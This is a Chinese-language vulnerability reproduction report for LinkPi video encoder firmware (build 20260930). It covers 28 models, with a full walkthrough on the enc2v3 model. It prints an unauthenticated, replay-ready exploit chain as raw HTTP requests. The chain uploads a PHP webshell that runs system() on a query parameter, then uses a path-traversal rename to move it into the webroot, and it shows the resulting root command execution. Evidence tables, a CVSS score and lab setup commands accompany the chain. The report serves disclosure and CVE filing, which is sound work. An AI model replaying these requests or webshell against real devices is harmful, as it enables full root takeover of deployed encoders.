# VULN-relay-updaterecordfilesname-traversal-rce —— LinkPi 20260930 多机型（28/28 机型 PASS，一 ID 一根因）：`relay.php` `Root::updateRecordFilesName` 目录重命名穿越（U 盘目录移到 webroot → PHP webshell，root RCE）

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（28/28，均 PASS）**：ahd01, c3531dv200, dec2, dp01, enc1, enc1pro, enc1v2, enc1v3, enc2, enc2v2_hi3531dv200, enc2v2_ss528, enc2v3, enc4_hi3531dv200, enc4_ss528, enc4s, enc4sp, enc5, enc5v2, enc8, enc9, encs1, encs1pro, encsh, encshv2, mini, rec1, uvc2, vga1
- **代表机型**：`enc2v3`（SS528V100）——本目录 `poc/VULN-relay-updaterecordfilesname-traversal-rce.py`、`evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap` 取自该机型
- **证据**：`evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap`（102 帧，sha256 `81b889de019540a627c7ba1289cb745beee511aed7f67b68705aaeef9d018494`，nonce `RV-2c3a041fcf6e3e16d9fd98ea`）；`poc/VULN-relay-updaterecordfilesname-traversal-rce.py`
- **估计严重度**：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 受影响机型与逐机型证据（28/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | ahd01 | HI3516CV610 | PASS | 2026-12-20T01:53:16Z | 102 | GET /upr_aeb41d36/x.php?c=id -> 'UPREN_RV_1ee9b720fd97f880c7ec65fa_aeb41d36\|REMOTE=192.168.65.1\|uid=0(root) gid=0(audio) groups=0(audio)'; client 192.168.65.1 |
| 2 | c3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:34:03Z | 102 | GET /upr_434a3eee/x.php?c=id -> 'UPREN_RV_5ee052da7dd06822e98725c6_434a3eee\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 3 | dec2 | SS626V100 | PASS | 2026-12-20T03:33:00Z | 102 | GET /upr_afca981e/x.php?c=id -> 'UPREN_RV_13f0c23a1c7cf9ed4da9a5a1_afca981e\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'; client 192.168.65.1 |
| 4 | dp01 | SS524V100 | PASS | 2026-12-20T02:43:34Z | 102 | GET /upr_49b32b53/x.php?c=id -> 'UPREN_RV_780b7a1282049d9d03dd16d9_49b32b53\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'; client 192.168.65.1 |
| 5 | enc1 | HI3520DV400 | PASS | 2026-12-19T17:16:04Z | 102 | GET /upr_aba7cc5f/x.php?c=id -> 'UPREN_RV_4ac0b6b264597a399d159390_aba7cc5f\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'; client 192.168.65.1 |
| 6 | enc1pro | SS928V100 | PASS | 2026-12-20T03:15:21Z | 102 | GET /upr_8de4622c/x.php?c=id -> 'UPREN_RV_397ef369645f53f4057a571f_8de4622c\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 7 | enc1v2 | HI3520DV400 | PASS | 2026-12-20T02:10:45Z | 102 | GET /upr_3a58843d/x.php?c=id -> 'UPREN_RV_b9c4c0dc86c90d403bd80c42_3a58843d\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'; client 192.168.65.1 |
| 8 | enc1v3 | SS524V100 | PASS | 2026-12-20T01:24:11Z | 102 | GET /upr_6f98c870/x.php?c=id -> 'UPREN_...\|REMOTE=192.168.65.1\|uid=0(root)...'; /usb/ listing empty after move |
| 9 | enc2 | HI3531DV100 | PASS | 2026-12-20T02:07:50Z | 102 | GET /upr_44307315/x.php?c=id -> 'UPREN_RV_12da119168f0a14004620632_44307315\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 10 | enc2v2_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:11:44Z | 102 | GET /upr_363934e3/x.php?c=id -> 'UPREN_RV_422b2d5a0d134957ffabe76c_363934e3\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 11 | enc2v2_ss528 | SS528V100 | PASS | 2026-12-20T02:56:46Z | 102 | GET /upr_7a5c845a/x.php?c=id -> 'UPREN_RV_73dc594e2945cf87407937e7_7a5c845a\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 12 | enc2v3 | SS528V100 | PASS | 2026-12-20T03:28:31Z | 102 | GET /upr_e18aaf9e/x.php?c=id -> 'UPREN_RV_2c3a041fcf6e3e16d9fd98ea_e18aaf9e\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 13 | enc4_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:35:13Z | 102 | GET /upr_2a553aa5/x.php?c=id -> 'UPREN_RV_b7396d2ff6e91f5fb13d7dfb_2a553aa5\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 14 | enc4_ss528 | SS528V100 | PASS | 2026-12-20T02:51:28Z | 102 | GET /upr_9339b3dd/x.php?c=id -> 'UPREN_RV_7210cff5bf8f79aaf1c2bac6_9339b3dd\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 15 | enc4s | SS524V100 | PASS | 2026-12-20T02:28:26Z | 102 | GET /upr_46673d05/x.php?c=id -> 'UPREN_RV_f354d387e00fec1a07322c30_46673d05\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'; client 192.168.65.1 |
| 16 | enc4sp | SS528V100 | PASS | 2026-12-20T03:04:15Z | 102 | GET /upr_165d18cc/x.php?c=id -> 'UPREN_RV_90e98574017ba6a0908ab05b_165d18cc\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 17 | enc5 | HI3531DV100 | PASS | 2026-12-20T02:20:50Z | 90 | GET /upr_3e0b1524/x.php?c=id -> 'UPREN_RV_630d2a28d6ad9c162f76af41_3e0b1524\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 18 | enc5v2 | SS528V100 | PASS | 2026-12-20T04:00:52Z | 102 | GET /upr_ce8c507e/x.php?c=id -> 'UPREN_RV_7b21702b3f59f5bf2f0a27c3_ce8c507e\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 19 | enc8 | SS528V100 | PASS | 2026-12-20T02:56:17Z | 102 | GET /upr_d1253aab/x.php?c=id -> 'UPREN_RV_dceb8e01716ded983e76f73c_d1253aab\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 20 | enc9 | HI3531DV100 | PASS | 2026-12-20T02:18:29Z | 102 | GET /upr_d12b72db/x.php?c=id -> 'UPREN_RV_a81f20d565c2b7b86498f7f9_d12b72db\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 21 | encs1 | SS524V100 | PASS | 2026-12-20T02:32:32Z | 102 | GET /upr_6ee4bc5e/x.php?c=id -> 'UPREN_...\|REMOTE=192.168.65.1\|uid=0(root)...'; /usb/ listing empty after move |
| 22 | encs1pro | SS928V100 | PASS | 2026-12-20T03:21:56Z | 102 | GET /upr_07d5fb14/x.php?c=id -> 'UPREN_RV_2dcf68f5b8ef15225a82e350_07d5fb14\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| 23 | encsh | HI3521DV100 | PASS | 2026-12-20T02:03:49Z | 102 | GET /upr_e42d04c4/x.php?c=id -> 'UPREN_RV_f4ede12bfdf9edc8bcd3bfb0_e42d04c4\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'; client 192.168.65.1 |
| 24 | encshv2 | SS524V100 | PASS | 2026-12-20T02:42:34Z | 102 | GET /upr_057d0b56/x.php?c=id -> 'UPREN_RV_fd236dfdd92f3aff34babd21_057d0b56\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'; client 192.168.65.1 |
| 25 | mini | HI3516CV610 | PASS | 2026-12-20T01:35:34Z | 102 | GET /upr_274f51a9/x.php?c=id -> 'UPREN_RV_c22380e6c9b8b695b4cd8494_274f51a9\|REMOTE=192.168.65.1\|uid=0(root) gid=0(audio) groups=0(audio)'; client 192.168.65.1 |
| 26 | rec1 | SS524V100 | PASS | 2026-12-20T02:44:29Z | 102 | GET /upr_786fb521/x.php?c=id -> 'UPREN_RV_a14a4d8e4b68cabc7e54cae9_786fb521\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'; client 192.168.65.1 |
| 27 | uvc2 | SS524V100 | PASS | 2026-12-20T02:39:56Z | 102 | GET /upr_6875a7e2/x.php?c=id -> 'UPREN_RV_094302ea149d42d5f3b7cabf_6875a7e2\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'; client 192.168.65.1 |
| 28 | vga1 | SS524V100 | PASS | 2026-12-20T04:00:41Z | 102 | GET /upr_384e449a/x.php?c=id -> 'UPREN_RV_7ebfecb6285544515a9c15b4_384e449a\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'; client 192.168.65.1 |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc2v3` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V3（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`）
- 组件：`/link/webflex/link/ctx/root.php` `Root::updateRecordFilesName()`（+ `createStorageFolder`、`uploadStorage.php` 辅助）
- 根因：
  - `Root::updateRecordFilesName()` 对 `newName` 未做 `resolveUsbPath()` 校验（`Root` 里唯一漏掉的方法），直接 `rename()` `/root/usb/<old>` → `/link/` 下的相对路径，`../../link/webflex/<x>` 可把 U 盘目录搬进 webroot。
  - `createStorageFolder` + `uploadStorage.php` 能把任意内容（含 PHP）放到 `/root/usb/<dir>/x.php`（该目录不在 webroot，不可执行）；之后被 rename 到 webflex 即执行。
- 触发：三步未认证：`POST /link/relay.php root/createStorageFolder` + `POST /link/upd/uploadStorage.php` 传 `x.php` → `POST /link/relay.php root/updateRecordFilesName` `newName=../../link/webflex/upr_<x>` → `GET /upr_<x>/x.php?c=id`。
- 可观察现象（实测）：
  - 对照：`/upr_<x>/x.php` 触发前 404；`/usb/upr_<x>/x.php` 404（不可执行）。
  - rename 返回 `重命名成功`；`GET /upr_363934e3/x.php?c=id` 返回 `UPREN_RV-...|REMOTE=192.168.65.1|uid=0(root)`。
  - `/usb/` 列表不再含该目录（已移出 /root/usb）。
- 证据：`evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap`（102 帧，sha256 `81b889de019540a627c7ba1289cb745beee511aed7f67b68705aaeef9d018494`）、`poc/VULN-relay-updaterecordfilesname-traversal-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。`/root/usb` 目录存在（镜像内存在，出厂即 `/files/`、`/usb/` 的 alias 目标；无 U 盘时 `is_dir('/root/usb')` 仍为真）。触发条件：能访问 Web 端口 80。
- 不需要会话、Digest 或任何凭据。
- 根因独立性：CVE-2026-155911 是 `delResFile` 的 `exec('rm ...')` 命令注入；`VULN-relay-saveconfigfile-filewrite-rce` 是 `saveConfigFile` 任意文件直写；`VULN-uploadres-traversal-rce` 是上传接口的路径穿越；本条是 `updateRecordFilesName` 的目录 rename 穿越（非写文件、非 exec）。
- 辅助步骤 `createStorageFolder`/`uploadStorage.php` 本身不越界（`uploadStorage` 拒绝 `..`、`/usb/*.php` 不执行）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v3-20260930.zip`（192,650,390 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc2v3-20260930.zip`；
  需经代理下载）
  - zip sha256：`7c27829c034662eba33ec65468fa1ba91c1a614a86ef9587eceed76ee4c83470`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4261 chunks，392,792,024 字节）sha256：`255d75174edeb9fa1063341b0b8dc28ee3fe019b2a235d88ae735ede8ad1162d`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB，sha256 `edb89e60a74eb09d039e2835994945c4068ad0ede730e794915a2a3db89dec83`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。
  - 文件核对（对比同芯片 ENC2V2 SS528V100 20260930 的解包 rootfs）：全 rootfs 仅 13 个文件不同
    （`link/config/{fac,board.json,config.json,hardware.json,group.json,netManager.json}`、`link/config/default/`
    下对应 5 个、`link/script/developer/.git/{index,logs/HEAD}`；另有 enc2v2 残留 `.board.json.swp` 本机型没有）。
    `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v3:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **本机型特征**（对比同芯片 ENC2V2 SS528V100 20260930）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28 → `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、TFT、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC2V3`，model=`ENC2V3`，chip=`SS528V100`，`gpio.type`=sysfs、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`interfaceV` 为 HDMI-A / HDMI-B；
     `extraVo`=`HDMI2`、`eth1`=false、`remote`=true、`button`=false（ENC2V2 为 `extraVo`=VGA、`eth1`=true、`remote`=false）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v3_20260930 linkpi-enc2v3:20260930
PORT=$(docker port linkpi_enc2v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-updaterecordfilesname-traversal-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-updaterecordfilesname-traversal-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /upr_e18aaf9e/x.php` | 404 |  |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 57 | `GET /usb/upr_e18aaf9e/x.php?c=id` | 404 |  |
| 70 | `POST /link/relay.php` | 200 |  |
| 83 | `GET /upr_e18aaf9e/x.php?c=id` | 200 |  |
| 95 | `GET /usb/` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-2c3a041fcf6e3e16d9fd98ea
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=62afe071adc94635ad4778fccfe483af; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /upr_<hex>/x.php` → 404

```http
GET /upr_e18aaf9e/x.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-2c3a041fcf6e3e16d9fd98ea
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：准备：`POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/upr_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-2c3a041fcf6e3e16d9fd98ea
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "upr_e18aaf9e"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=bc81c468fac7e74f5e3829e4ab9633ce; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：上传：未认证 `POST /link/upd/uploadStorage.php`（multipart，写 `x.php` 到该目录）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 435
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----lptrav747669d9dbc84bdfadb7bd1dd39ffa0d
X-Repro-Nonce: RV-2c3a041fcf6e3e16d9fd98ea
Connection: close

------lptrav747669d9dbc84bdfadb7bd1dd39ffa0d
Content-Disposition: form-data; name="path"

upr_e18aaf9e
------lptrav747669d9dbc84bdfadb7bd1dd39ffa0d
Content-Disposition: form-data; name="file"; filename="x.php"
Content-Type: application/octet-stream

<?php echo "UPREN_RV_2c3a041fcf6e3e16d9fd98ea_e18aaf9e|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|"; system($_GET["c"] ?? "id"); ?>
------lptrav747669d9dbc84bdfadb7bd1dd39ffa0d--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=df8766f2814fa7a8427e19bbdfe96aeb; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 5 步：路径穿越重命名：`POST /link/relay.php` → `root/updateRecordFilesName`，`newName=../../link/webflex/upr_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 121
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-2c3a041fcf6e3e16d9fd98ea
Connection: close

{"url": "root/updateRecordFilesName", "data": {"lastName": "upr_e18aaf9e", "newName": "../../link/webflex/upr_e18aaf9e"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=08e75b9aab3c1b9f8b4efd845248249e; path=/

{
    "data": "",
    "status": "success",
    "msg": "重命名成功"
}
```

### 第 6 步：读回：`GET /upr_<hex>/x.php?c=id` → 200，`uid=0(root)`

```http
GET /upr_e18aaf9e/x.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-2c3a041fcf6e3e16d9fd98ea
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

UPREN_RV_2c3a041fcf6e3e16d9fd98ea_e18aaf9e|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 7 步：`GET /usb/` → 200（目录已不在了：被移入 webflex）

```http
GET /usb/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-2c3a041fcf6e3e16d9fd98ea
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
]
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap`：**102 帧**；sha256 `81b889de019540a627c7ba1289cb745beee511aed7f67b68705aaeef9d018494`
- nonce：`RV-2c3a041fcf6e3e16d9fd98ea`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57883`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /upr_e18aaf9e/x.php is 404 before trigger: HTTP 404 body='File not found.'` |
| PASS | `setup: createStorageFolder + uploadStorage.php place /root/usb/upr_e18aaf9e/x.php: mkdir HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "创建成功"' ; upload HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "上传成功"'` |
| PASS | `control: GET /usb/upr_e18aaf9e/x.php -> 404 (not executable before the move): HTTP 404 body='File not found.'` |
| PASS | `trigger: POST /link/relay.php root/updateRecordFilesName newName='../../link/webflex/upr_e18aaf9e' -> 重命名成功: HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "重命名成功"\n}'` |
| PASS | `readback: GET /upr_e18aaf9e/x.php?c=id runs as root and echoes run marker: HTTP 200 body='UPREN_RV_2c3a041fcf6e3e16d9fd98ea_e18aaf9e/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: non-loopback client address (PHP REMOTE_ADDR via webshell): REMOTE_ADDR='192.168.65.1'` |
| PASS | `verify: /usb/ no longer lists upr_e18aaf9e (directory moved out of /root/usb): HTTP 200 /usb/ body='[\r\n]'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机有 U 盘/多分区时的挂载点差异。
- `newName` 落在 `/root/usb` 外但非 webroot 的其它后果（如移动 `/link/config` → DoS）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-updaterecordfilesname-traversal-rce.md`
